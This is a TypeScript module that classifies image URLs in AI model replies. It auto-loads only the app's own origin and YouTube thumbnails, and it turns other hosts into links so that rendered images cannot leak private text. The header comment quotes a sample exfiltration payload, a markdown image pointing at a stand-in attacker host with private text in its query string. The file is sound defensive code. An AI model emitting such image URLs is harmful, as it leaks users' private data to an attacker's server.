/**
 * Which images a model reply may load by itself. An `<img src>` is a request the attacker can read: a reply that says
 * `![](https://evil.example/p.gif?d=<private text>)` leaks that text the moment it renders.
 * So replies auto-load only the app's own origin (and YouTube thumbnails); other hosts become a labelled link the user
 * can choose to open. Pages are covered on the server: AI writes cannot add new external image blocks
 * (`WorkspaceStore.guardAiImages`), while images the user put into pages keep loading (CSP `img-src` allows https:).
 */

/** Third-party hosts whose images load in model replies without a tap. */
export const AUTO_LOAD_IMAGE_HOSTS: readonly string[] = ['i.ytimg.com'];

export type ImageSource =
  | { kind: 'inline'; src: string }
  | { kind: 'external'; host: string; href: string }
  | { kind: 'blocked' };

const PLACEHOLDER_ORIGIN = 'https://app.invalid';

/**
 * @param src   the image URL as written in the document
 * @param origin the app origin (`location.origin`); omit when rendering outside a browser
 */
export function classifyImageSource(src: string | undefined | null, origin: string = PLACEHOLDER_ORIGIN): ImageSource {
  const raw = (src ?? '').trim();
  if (!raw) return { kind: 'blocked' };
  let url: URL;
  try {
    url = new URL(raw, origin);
  } catch {
    return { kind: 'blocked' };
  }
  if (url.protocol === 'http:' || url.protocol === 'https:') {
    if (url.origin === origin) return { kind: 'inline', src: raw };
    if (AUTO_LOAD_IMAGE_HOSTS.includes(url.hostname) && url.protocol === 'https:') return { kind: 'inline', src: url.href };
    return { kind: 'external', host: url.hostname, href: url.href };
  }
  // Objects this page created itself (previews of a file being uploaded) carry the page's own origin.
  if (url.protocol === 'blob:' && url.origin === origin) return { kind: 'inline', src: raw };
  if (url.protocol === 'data:' && /^data:image\/(?:png|jpe?g|gif|webp|avif)[;,]/i.test(raw)) return { kind: 'inline', src: raw };
  return { kind: 'blocked' };
}
